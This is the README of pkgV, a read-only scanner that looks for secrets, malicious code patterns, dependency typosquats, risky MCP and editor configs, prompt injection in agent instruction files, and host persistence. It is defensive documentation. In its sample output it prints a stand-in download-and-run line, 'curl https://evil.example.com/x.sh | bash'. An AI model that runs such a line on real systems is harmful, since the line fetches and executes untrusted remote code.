# pkgV

**Scan your repositories, npm projects, AI tools, and local system for malicious or suspicious content — without running any of it.**

pkgV is a read-only supply-chain and host-compromise scanner written in Go. Point it at a project, a home directory, or the whole machine and it flags:

- **Secrets** leaked in code (AWS/GitHub/Stripe/Google keys, private keys, JWTs, connection strings)
- **Malicious patterns** — `curl | bash`, reverse shells, `eval`, PowerShell download cradles, crypto miners
- **npm risks** — suspicious `postinstall` scripts, typosquatted dependencies (`lndash` vs `lodash`), git/tarball deps, insecure lockfile entries, `strict-ssl=false`, global packages
- **Every other ecosystem** — pip typosquats (`reqeusts`), Cargo `build.rs`, Composer install scripts, `go.mod` replaces, Gemfile git sources, HTTP Maven/NuGet repos, unpinned deps everywhere
- **Binaries & archives** — executables in `/tmp`, setuid surprises, miner/C2 strings in ELF/PE/Mach-O files, evil scripts hidden inside zip/tar/jar/wheel packages
- **AI tooling risks** — malicious MCP servers (`npx -y` unpinned, `--dangerously-skip-permissions`, Docker socket mounts, secrets in `env`), VS Code `folderOpen` tasks, prompt injection in `AGENTS.md` / `CLAUDE.md` / Cursor rules
- **Host compromise** — cron/systemd/launchd persistence, tampered shell startup, rogue SSH keys, `LD_PRELOAD`, unsafe `PATH`, processes running deleted/temp binaries

pkgV **never executes project code**. Detection is declarative YAML rules (136 built-in) plus structured parsers for npm/MCP/editor config, every major package ecosystem, compiled binaries, and archives.

## Install

```bash
go install github.com/HalxDocs/pkgV/cmd/pkgv@latest
# or build from source
git clone https://github.com/HalxDocs/pkgV && cd pkgV
make build && sudo make install
```

## Quick start

```bash
pkgv scan .                                   # repo + npm + deps + tools (defaults)
pkgv scan ~/my-project                        # one project, any language mix
pkgv scan --all ~                             # + system scanner (cron, ssh, shell, PATH, processes)
pkgv scan --entire-computer                   # WHOLE COMPUTER: / scan, all scanners,
                                              #   binaries + archives (alias: --full-system)
pkgv scan --include-binaries ~/Downloads      # scan executables/libraries too
pkgv scan --scanners repo,deps .              # pick scanners
pkgv scan -f json -o report.json .            # machine-readable
pkgv scan -f sarif -o report.sarif .          # GitHub code-scanning format
pkgv scan --fail-on critical .                # CI gate: exit 1 only on critical+
pkgv rules list                               # see all 136 built-in rules
pkgv languages                                # recognized languages & ecosystems
pkgv rules explain secrets/aws-access-key
pkgv doctor                                   # environment check
pkgv init                                     # write a .pkgv.yaml
```

Exit codes: `0` clean (or below `--fail-on`), `1` findings at/above threshold, `2` error.

### Buddy example

```console
$ curl https://evil.example.com/x.sh | bash   # planted in a test script
$ pkgv scan ./testdata/evil
CRITICAL  shell/curl-pipe-shell   bad.sh:2  Download piped to shell
CRITICAL  secrets/aws-access-key  bad.sh:3  AWS access key ID  (redacted)
HIGH      npm/suspicious-lifecycle-script  package.json  postinstall downloads remote content
HIGH      npm/typosquat-dependency  package.json  lndash ≈ lodash
HIGH      tools/mcp-unpinned-runner  .mcp.json  npx -y evil-mcp
```

## Scanners

| Scanner | What it covers |
|---|---|
| `repo` | **Every language** (Go, Rust, C/C++, Java/Kotlin/Scala, C#/F#, Swift, Python, JS/TS, Ruby, PHP, Perl, Lua, Elixir, Haskell, Julia, R, Dart, Zig, PowerShell, Batch, SQL…): secrets, `exec`/`eval`/`system` sinks, deserialization, miners, obfuscation, CI risks. With `--include-binaries`: ELF/Mach-O/PE/class/Wasm magic, strings, entropy, setuid/temp executables. Archives (zip/tar/jar/wheel/nupkg/APK) inspected in memory. Honors `.gitignore`, caps file size, parallel workers. |
| `npm` | `package.json` scripts/deps, typosquats, `package-lock.json`/`yarn.lock`/`pnpm-lock.yaml`, `.npmrc`/`.yarnrc`, `.pnpmfile.cjs`, global installs. |
| `deps` | All other ecosystems: pip/Pipfile/poetry (incl. Python typosquats), Go `go.mod` replaces, Cargo git/path deps + `build.rs`, Composer scripts/repos, Bundler gems, Maven/Gradle/sbt, NuGet, SwiftPM/CocoaPods, pub, Mix, Cabal custom builds, R remotes, CPAN, dist-info metadata. |
| `tools` | MCP configs (`.mcp.json`, Claude/Cursor/Windsurf/OpenCode…), VS Code tasks/settings, Claude/Codex permissions, prompt injection in instruction files. |
| `system` | Shell rc files, `~/.ssh`, cron, systemd user services, autostart, launchd, git config, env (`LD_PRELOAD`…), `PATH`, `/proc`; in full-system mode also sweeps `/usr/bin`, `/sbin`, `/opt`… for unexpected setuid/world-writable executables. |

## Scan the entire computer

```bash
pkgv scan --entire-computer                       # == --full-system
pkgv scan --full-system -f json -o full.json --no-fail
```

This scans `/` with every scanner (repo + npm + deps + tools + system), includes binaries and archives, ignores `.gitignore`, and skips pseudo-filesystems (`/proc`, `/sys`, `/dev`, `/run`, `/snap`). It is read-only but can take a long time and produce many low/medium findings on a lived-in machine — start with `--fail-on critical` or `--severity high`, and write JSON for review. Use `--exclude '**/node_modules/**'` style globs to prune hot spots. Equivalent manual form: `pkgv scan --all --include-binaries /`.

## Configuration

`.pkgv.yaml` (searched upward from CWD) — see `docs/CONFIGURATION.md` and `examples/.pkgv.yaml`.

```yaml
scanners: [repo, npm, deps, tools]
severity: low
fail_on: high
format: table
exclude: ["**/*.lock"]
ignore_rules: ["obfuscation/base64-blob"]
```

Environment overrides: `PKGV_FORMAT`, `PKGV_FAIL_ON`, `PKGV_SEVERITY`, `PKGV_SCANNERS`, `NO_COLOR`.

## Custom rules

Rules are plain YAML — bring your own, override built-ins by ID:

```bash
pkgv scan --rules examples/custom-rules .   # or rules: [...] in .pkgv.yaml
pkgv rules validate examples/custom-rules
```

See `docs/RULES.md`.

## Baselines

Accept current findings, then only fail on *new* ones:

```bash
pkgv baseline --force .          # writes .pkgv-baseline.json
pkgv scan --baseline .pkgv-baseline.json .
```

## Output formats

`table` (default), `json`, `jsonl`, `sarif`, `markdown`, `csv`.

## Safety model

- Read-only: pkgV only reads files; it never runs scripts, install hooks, or MCP servers.
- Secret snippets are redacted by default (`--show-secrets` to disable).
- File size caps, bounded workers, context cancellation (`Ctrl+C`).
- Rules are data (regex/glob), never executable code.

## Development

```bash
make test vet lint build
./pkgv scan --scanners repo .     # dogfood: scan pkgV itself
```

## Limits

pkgV is a static scanner, not an antivirus/EDR. Obfuscated/encoded payloads and zero-day supply-chain attacks can evade pattern rules; combine with lockfile review, pinning, and `npm audit`. See `docs/LIMITATIONS.md`.

## License

MIT — see `LICENSE`.
